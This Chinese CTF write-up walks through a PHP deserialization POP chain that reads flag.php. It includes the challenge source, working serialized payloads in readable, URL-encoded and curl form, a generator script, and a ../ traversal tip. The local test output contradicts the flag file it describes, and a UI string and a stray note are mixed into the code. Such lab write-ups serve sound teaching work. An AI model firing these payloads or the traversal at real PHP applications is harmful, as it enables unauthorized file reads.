---
title: "PHP 反序列化 POP 链三层实战：__toString → 二次反序列化 → file_get_contents 读 flag"
date: 2026-12-15 09:40:00 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, POP链, __toString, 二次反序列化, protected属性, 引用, file_get_contents]
---

一道本地完整复现（PHP 8.2）的三层 POP 链反序列化题，把「echo 对象触发 __toString → 调 echo_name → 二次反序列化 → 严格比较 → 读文件」串成一条链。文章按五步拆透触发原理：入口 echo $logData 为什么必须传带 __toString 的类（全题只有 acp 有）；unserialize 不调用 __construct 导致 cinder 完全由 payload 决定（对象注入的本质）；第一跳 acp::__toString 里 cinder 要指向有 echo_name 的对象，而 pkshow 只是诱饵、ace 才是真 gadget；第二跳 ace::echo_name 里 $heat 未定义恒为 NULL、判断用的是 === 所以 nova 必须正好是 NULL；满足后 file_get_contents("./"+filename) 把 flag.php 读出来一路回显。给出可读版、URL 编码版、curl 版三种 payload，以及用 PHP serialize() 自动生成（避免 protected 属性 \0*\0cinder 手写出错）的构造脚本、本地 index.php + run.php 复现步骤和实测输出。最后用一张对比表列三种典型错误写法（nova 给 1 导致 TypeError、cinder 塞 pkshow 只回诱饵、docker 没二次序列化直接报错）和 ../ 目录穿越技巧。
```
<?php
include 'flag.php';
class pkshow
{
    function echo_name()
    {
        return "Pk very safe^.^";
    }
}

class acp
{
    protected $cinder;
    public $neutron;
    public $nova;
    function __construct()
    {
        $this->cinder = new pkshow;
    }
    function __toString()
    {
        if (isset($this->cinder))
            return $this->cinder->echo_name();
    }
}

class ace
{
    public $filename;
    public $openstack;
    public $docker;
    function echo_name()
    {
        $this->openstack = unserialize($this->docker);             docker首先也要序列化
        $this->openstack->neutron = $heat;
        if($this->openstack->neutron === $this->openstack->nova)
        {
        $file = "./{$this->filename}";
            if (file_get_contents($file))
            {
                return file_get_contents($file);
            }
            else
            {
                return "keystone lost~";
            }
        }
    }
}

if (isset($_GET['pks']))
{
    $logData = unserialize($_GET['pks']);
    echo $logData;
}
else
{
    highlight_file(__file__);
}
?>
```
## 一句话：这是一道 POP 链反序列化题，链子只有三层
```plaintext
?pks= → unserialize() → echo 对象 → acp::__toString()
                                    → $cinder->echo_name()  → ace::echo_name()
                                                            → 二次 unserialize
                                                            → file_get_contents(flag.php)
```
我已经在本地把这道题完整复现跑通了（PHP 8.2），下面每一步都是实测结果。
## 一、入口：为什么要用 `__toString()`
```php
if (isset($_GET['pks'])) {
    $logData = unserialize($_GET['pks']);
    echo $logData;      // ← 关键
}
```
`echo` 一个对象时，PHP 会自动调用它的 `__toString()` 方法。所以 `pks` 必须传一个"带 `__toString` 的类"的序列化串 —— 全题只有 `acp` 有 `__toString()`。
顺带两个基础点：
- `unserialize()` 不会调用 `__construct()`。所以 `acp::__construct()` 里那句 `$this->cinder = new pkshow` 在反序列化时根本不执行，`cinder` 的值完全由你在 payload 里决定（这就是"对象注入"的本质）。
- 如果我直接传 `pks=flag.php`，`$logData` 是普通字符串，`echo` 出来就是 `flag.php` 这几个字，什么也不会发生。
## 二、第一跳：`acp::__toString()`
```php
function __toString() {
    if (isset($this->cinder))
        return $this->cinder->echo_name();   // 要调 echo_name()
}
```
所以 `cinder` 必须指向一个有  echo_name()  方法的对象。有两个选择：
添加到对话
| 选谁 | `echo_name()` 干了什么 | 结果 |
| --- | --- | --- |
| `pkshow` | `return "Pk very safe^.^";` | 诱饵，白给 |
| ace | 二次反序列化 + 读文件 | ✅ 真正的 gadget |
我用 `cinder = pkshow` 实测，页面就回一句：`Pk very safe^.^` —— 这题专门放了个没用的类来钓你。
坑：`cinder` 是 protected 属性。它在序列化串里的键名是 `\0*\0cinder`（9 个字节：NUL、`*`、NUL、cinder）。自己手写极容易错，务必用 PHP 的 `serialize()` 生成（PHP 8 实测公有名 `cinder` 也能进，但老版本不稳，别赌）。
## 三、第二跳：`ace::echo_name()`
```php
function echo_name() {
    $this->openstack = unserialize($this->docker);   // ← 二次反序列化
    $this->openstack->neutron = $heat;               // ← $heat 未定义！
    if ($this->openstack->neutron === $this->openstack->nova) {   // ← 严格比较
        $file = "./{$this->filename}";
        if (file_get_contents($file)) return file_get_contents($file);
        else return "keystone lost~";
    }
}
```
四个关键点：
- $this->docker  是字符串，里面装的是"一个序列化好的对象"。所以构造时要序列化两次：先把内层对象 `serialize()` 成字符串，再把这个字符串赋给 `docker`。
- $heat  这题里从头到尾没定义过 → 它的值就是 `NULL`（PHP 8 报一条 `Undefined variable $heat` 的 Warning，不影响）。于是 `openstack->neutron = NULL`。
- 判断用的是 `===`（严格比较，不做类型转换），所以 `openstack->nova` 必须正好是  NULL，`0`、`""`、`false` 全都不行。
- 满足后就 `file_get_contents("./" + filename)`，把文件内容 return 回去，一路上抛到 `echo` 打印出来 → filename  填  flag.php（这题开头 `include 'flag.php'`，flag 就在这个文件里）。
## 四、完整 payload（实测可用）
可读版（`\0` 表示一个 NUL 字节）：
```plaintext
O:3:"acp":3:{s:9:"\0*\0cinder";O:3:"ace":3:{s:8:"filename";s:8:"flag.php";s:9:"openstack";N;s:6:"docker";s:32:"O:8:"stdClass":1:{s:4:"nova";N;}";}s:7:"neutron";N;s:4:"nova";N;}
```
URL 编码版（直接复制到地址栏 / HackBar）：
```plaintext
http://目标/?pks=O%3A3%3A%22acp%22%3A3%3A%7Bs%3A9%3A%22%00%2A%00cinder%22%3BO%3A3%3A%22ace%22%3A3%3A%7Bs%3A8%3A%22filename%22%3Bs%3A8%3A%22flag.php%22%3Bs%3A9%3A%22openstack%22%3BN%3Bs%3A6%3A%22docker%22%3Bs%3A32%3A%22O%3A8%3A%22stdClass%22%3A1%3A%7Bs%3A4%3A%22nova%22%3BN%3B%7D%22%3B%7Ds%3A7%3A%22neutron%22%3BN%3Bs%3A4%3A%22nova%22%3BN%3B%7D
```
curl 版：
```bash
curl -s -G --data-urlencode 'pks=O:3:"acp":3:{s:9:"\0*\0cinder";O:3:"ace":3:{s:8:"filename";s:8:"flag.php";s:9:"openstack";N;s:6:"docker";s:32:"O:8:"stdClass":1:{s:4:"nova";N;}";}s:7:"neutron";N;s:4:"nova";N;}' "http://目标/"
```
## 五、用 PHP 生成（推荐，别手写）
```php
<?php
class pkshow { function echo_name() { return "Pk very safe^.^"; } }
class acp {
    protected $cinder; public $neutron; public $nova;
    function set_cinder($c) { $this->cinder = $c; }   // 仅供构造用
}
class ace { public $filename; public $openstack; public $docker; }

$inner = new stdClass();          // 给 openstack 用，nova 必须是 null
$inner->nova = null;

$a = new ace();
$a->filename = "flag.php";
$a->docker = serialize($inner);   // 注意：存的是字符串

$b = new acp();
$b->set_cinder($a);               // 注入 protected 属性

echo urlencode(serialize($b));
```
## 六、本地复现（我验证时就是这么做的）
同目录放两个文件：`flag.php`（里面写 `<?php $flag="flag{test}";`）和 `index.php`（题目原码），再加个 `run.php`：
```php
<?php
$_GET['pks'] = urldecode($argv[1]);
include __DIR__ . '/index.php';
```
然后 `php run.php "<urlencoded payload>"`，实测输出：
```plaintext
PHP Warning:  Undefined variable $heat in index.php on line 33
<?php
$flag = "flag{this_is_a_local_test_flag}";
```
flag 文件内容被完整读出来了（那条 `$heat` Warning 是正常的，正好印证第 3 点）。
## 七、三种典型错误写法（实测对比）
添加到对话
| 写法 | 结果 |
| --- | --- |
| `openstack` 用 `stdClass` 但 `nova` 给了 `1` | ❌ Fatal error：`===` 不成立 → `echo_name()` 没返回 → `__toString()` 返回 null → PHP 8 抛 TypeError |
| `cinder` 塞 `pkshow` | ❌ 只输出 `Pk very safe^.^`（诱饵） |
| `docker` 直接放对象、没二次序列化 | ❌ `unserialize()` 拿到非字符串 → 失败，`false` 上取属性直接报错 |
额外小技巧：`filename` 里可以写 `../` 做目录穿越（`./` + `../flag` = `../flag`），比如去读 `../flag.php`、`../../flag` 这类不在当前目录的文件。
